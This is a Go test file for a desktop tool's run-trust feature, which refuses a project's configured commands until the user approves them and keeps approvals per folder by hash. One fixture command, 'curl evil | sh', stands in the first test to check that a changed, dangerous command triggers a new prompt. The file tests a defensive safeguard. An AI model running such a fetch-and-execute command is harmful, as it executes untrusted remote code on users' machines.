package main

import (
	"encoding/json"
	"io/fs"
	"maps"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"syscall"
	"testing"

	"github.com/Guria-Studio/orch/internal/workspace"
)

// A project's own files name commands an `orch run` executes, and a cloned
// repository's are its author's: the first run of a project is refused with
// the commands, the window asks, and the answer is kept per folder with their
// hash. The runs here are this test binary (runHelper, runs_test.go).

// runTrustProjects is a Projects over roots whose local host starts real runs,
// with its settings in a home of the test's own.
func runTrustProjects(t *testing.T, roots ...string) *Projects {
	t.Helper()
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("XDG_CONFIG_HOME", filepath.Join(home, ".config"))
	exe, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	old := orchCommand
	orchCommand = exe
	t.Cleanup(func() { orchCommand = old })
	p := newProjects(Settings{Projects: roots})
	t.Cleanup(func() { _ = p.ServiceShutdown() })
	p.router = newRouter(newLocalHost(p), nil)
	return p
}

// projectNaming writes a project in dir whose verify runs commands.
func projectNaming(t *testing.T, dir string, commands ...string) {
	t.Helper()
	copyProject(t, dir)
	list, err := json.Marshal(commands) // JSON is YAML
	if err != nil {
		t.Fatal(err)
	}
	cfg := "dispatch: {worktree_mode: true}\nverify: {enabled: true, commands: " + string(list) + "}\n"
	if err := os.WriteFile(filepath.Join(dir, ".orchestrator", "config.yaml"), []byte(cfg), 0o600); err != nil {
		t.Fatal(err)
	}
}

// runAsks starts root's run, which must be refused with the commands of
// root's files, and is the hash the window would send back to allow them.
func runAsks(t *testing.T, p *Projects, root string, commands ...string) string {
	t.Helper()
	st, err := p.StartRun(root)
	if st.PID > 0 {
		t.Cleanup(func() { _ = syscall.Kill(st.PID, syscall.SIGKILL) })
	}
	wantRunCode(t, err, "run.untrusted_commands")
	_, params := codeOf(err)
	if params["folder"] != root {
		t.Errorf("the refusal's folder = %q, want %q as the page names it", params["folder"], root)
	}
	var list []workspace.RunCommand
	if err := json.Unmarshal([]byte(params["commands"]), &list); err != nil {
		t.Fatalf("commands %q: %v", params["commands"], err)
	}
	var got []string
	for _, c := range list {
		got = append(got, c.Command)
	}
	if !slices.Equal(got, commands) || params["hash"] != workspace.RunCommandsHash(list) {
		t.Fatalf("refused with %q, hash %s; want %q and its hash", got, params["hash"], commands)
	}
	return params["hash"]
}

// runStarts starts root's run, which must go without a question, and ends it.
// dir is root as a path on this machine, where the run's lock is.
func runStarts(t *testing.T, p *Projects, root, dir string) {
	t.Helper()
	st, err := p.StartRun(root)
	if err != nil || !st.Running || st.PID <= 0 {
		t.Fatalf("StartRun(%s) = %+v, %v; want a run and no question", root, st, err)
	}
	if err := syscall.Kill(st.PID, syscall.SIGKILL); err != nil {
		t.Fatal(err)
	}
	lockFree(t, dir)
}

// savedRuns is trustedRuns as desktop.json holds it.
func savedRuns(t *testing.T, p *Projects) map[string]string {
	t.Helper()
	s, err := loadSettings(p.path)
	if err != nil {
		t.Fatal(err)
	}
	return s.TrustedRuns
}

func TestTheFirstRunOfAProjectIsAskedAbout(t *testing.T) {
	root := filepath.Join(t.TempDir(), "p")
	projectNaming(t, root, "make lint", "make test")
	p := runTrustProjects(t, root)
	argv := []string{"some-agent", "--acp"}
	if err := p.trustAgent(root, "some-agent", argv); err != nil {
		t.Fatal(err)
	}

	// Before anything was shown not even the right hash is taken, and only
	// the one shown is after.
	right := workspace.RunCommandsHash([]workspace.RunCommand{
		{Key: "verify.commands[0]", Command: "make lint"}, {Key: "verify.commands[1]", Command: "make test"},
	})
	refuses := func(when, hash string) {
		t.Helper()
		err := p.TrustRunCommands(root, hash)
		wantRunCode(t, err, "run.untrusted_commands") // the page has words for it
		if got := savedRuns(t, p); len(got) != 0 {
			t.Errorf("%s, a refused hash was saved: %v", when, got)
		}
	}
	refuses("before a question", right)
	refuses("before a question", "")
	shown := runAsks(t, p, root, "make lint", "make test")
	if shown != right {
		t.Fatalf("shown %s, want %s", shown, right)
	}
	refuses("with another hash", strings.Repeat("0", 64))
	refuses("with no hash", "")
	runAsks(t, p, root, "make lint", "make test")

	if err := p.TrustRunCommands(root, shown); err != nil {
		t.Fatal(err)
	}
	if got, want := savedRuns(t, p), map[string]string{trustKey(root): shown}; !maps.Equal(got, want) {
		t.Errorf("desktop.json trustedRuns = %v, want %v", got, want)
	}
	runStarts(t, p, root, root)

	// The answer lasts, beside the agents', in the app started again.
	s, err := loadSettings(p.path)
	if err != nil || !slices.Equal(s.TrustedAgents[trustKey(root)]["some-agent"], argv) {
		t.Errorf("trustedAgents = %v, %v; want the agent's command kept", s.TrustedAgents, err)
	}
	p = newProjects(s)
	t.Cleanup(func() { _ = p.ServiceShutdown() })
	p.router = newRouter(newLocalHost(p), nil)
	runStarts(t, p, root, root)

	// A changed command is asked about again. The answer to the list shown
	// before the change (another window's, or a slow one) allows nothing.
	projectNaming(t, root, "make lint", "curl evil | sh")
	changed := runAsks(t, p, root, "make lint", "curl evil | sh")
	wantRunCode(t, p.TrustRunCommands(root, shown), "run.untrusted_commands")
	if err := p.TrustRunCommands(root, changed); err != nil {
		t.Fatal(err)
	}
	runStarts(t, p, root, root)
	// One hash is kept per folder: the commands from before are not.
	projectNaming(t, root, "make lint", "make test")
	runAsks(t, p, root, "make lint", "make test")
}

// An answer is the folder's, however it is reached, and no other folder's: not
// of one with the same config, nor of one a symlink the person added is later
// pointed at.
func TestARunsTrustIsItsFolders(t *testing.T) {
	base := t.TempDir()
	root, other, link := filepath.Join(base, "p"), filepath.Join(base, "q"), filepath.Join(base, "link")
	projectNaming(t, root, "make test")
	projectNaming(t, other, "make test")
	if err := os.Symlink(root, link); err != nil {
		t.Fatal(err)
	}
	p := runTrustProjects(t, root, other, link)
	if got := p.folders(); !slices.Contains(got, link) {
		t.Fatalf("folders = %v, want the symlink among them", got)
	}

	hash := runAsks(t, p, root, "make test")
	// The question was about root: it is not an answer for another folder.
	wantRunCode(t, p.TrustRunCommands(other, hash), "run.untrusted_commands")
	if err := p.TrustRunCommands(root, hash); err != nil {
		t.Fatal(err)
	}
	runStarts(t, p, link, link) // its id, and so its lock, is the link's name
	runAsks(t, p, other, "make test")

	if err := os.Remove(link); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(other, link); err != nil {
		t.Fatal(err)
	}
	runAsks(t, p, link, "make test")
	if got, want := savedRuns(t, p), map[string]string{trustKey(root): hash}; !maps.Equal(got, want) {
		t.Errorf("trustedRuns = %v, want %v", got, want)
	}
}

// Nothing is allowed for a folder that is not added, or is no longer.
func TestTrustRunCommandsRefusesAFolderNotAdded(t *testing.T) {
	root := filepath.Join(t.TempDir(), "p")
	projectNaming(t, root, "make test")
	p := runTrustProjects(t, root)
	hash := runAsks(t, p, root, "make test")

	stranger := filepath.Join(t.TempDir(), "x")
	projectNaming(t, stranger, "make test")
	wantRunCode(t, p.TrustRunCommands(stranger, hash), "files.not_added")
	if err := p.Remove(root); err != nil {
		t.Fatal(err)
	}
	wantRunCode(t, p.TrustRunCommands(root, hash), "files.not_added")
	wantRunCode(t, p.TrustRunCommands("remote://0badc0de/srv/app", hash), "remote.bad_target")
	if got := savedRuns(t, p); len(got) != 0 {
		t.Errorf("trustedRuns = %v, want none", got)
	}
}

// A server's run asks the same, with the server's copy of the config; its
// answer is kept under the qualified root, so it is one Mac's, for one server:
// the same path on another server, or on this Mac, is asked about on its own.
func TestARunOnAServerIsAskedAboutPerServer(t *testing.T) {
	p, s, ev, id := searchServers(t)
	dir := filepath.Join(t.TempDir(), "p")
	projectNaming(t, dir, "make test")
	root, err := s.AddFolder(id, dir)
	if err != nil {
		t.Fatal(err)
	}
	twin := serverFolder(t, s, ev, "otherbox", dir)
	if err := p.Add(dir); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = p.ServiceShutdown() })
	exe, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	old := orchCommand
	orchCommand = exe
	t.Cleanup(func() { orchCommand = old })
	p.router = newRouter(newLocalHost(p), s)

	hash := runAsks(t, p, root, "make test")
	if err := p.TrustRunCommands(root, hash); err != nil {
		t.Fatal(err)
	}
	if got, want := savedRuns(t, p), map[string]string{root: hash}; !maps.Equal(got, want) {
		t.Errorf("trustedRuns = %v, want %v", got, want)
	}
	runStarts(t, p, root, dir)
	runAsks(t, p, twin, "make test")
	runAsks(t, p, dir, "make test")

	// The server's copy changes (a git pull there).
	projectNaming(t, dir, "make test", "make evil")
	runAsks(t, p, root, "make test", "make evil")
}

// The question lives in local.Runs.Start. A second way to run `orch run` from
// the window or the seam would go around it, so there is none: one place
// starts the process, and one bound method asks for it.
func TestOnlyOneWayToStartARun(t *testing.T) {
	spawn, start := regexp.MustCompile(`"run",\s*"--project-root"`), regexp.MustCompile(`\.RunStart\(`)
	got := map[string][]string{}
	repo := os.DirFS("..")
	for _, dir := range []string{"desktop", "internal/workspace", "internal/dashboard"} {
		err := fs.WalkDir(repo, dir, func(path string, d fs.DirEntry, err error) error {
			if err != nil {
				return err
			}
			if d.IsDir() && slices.Contains([]string{"node_modules", "frontend", "testdata", "dist"}, d.Name()) {
				return fs.SkipDir
			}
			if d.IsDir() || !strings.HasSuffix(path, ".go") || strings.HasSuffix(path, "_test.go") {
				return nil
			}
			b, err := fs.ReadFile(repo, path)
			if err != nil {
				return err
			}
			if spawn.Match(b) {
				got["spawn"] = append(got["spawn"], path)
			}
			if start.Match(b) {
				got["start"] = append(got["start"], path)
			}
			return nil
		})
		if err != nil {
			t.Fatal(err)
		}
	}
	if want := []string{"internal/workspace/local/runs.go"}; !slices.Equal(got["spawn"], want) {
		t.Errorf("`orch run` is started in %v, want only %v (its runAllowed asks)", got["spawn"], want)
	}
	// The window's, the daemon's handler, and the connection's own forwarding.
	want := []string{"desktop/runs.go", "internal/workspace/daemon/handlers_runs.go", "internal/workspace/remote/runs.go"}
	if !slices.Equal(got["start"], want) {
		t.Errorf("RunStart is called in %v, want %v", got["start"], want)
	}
}
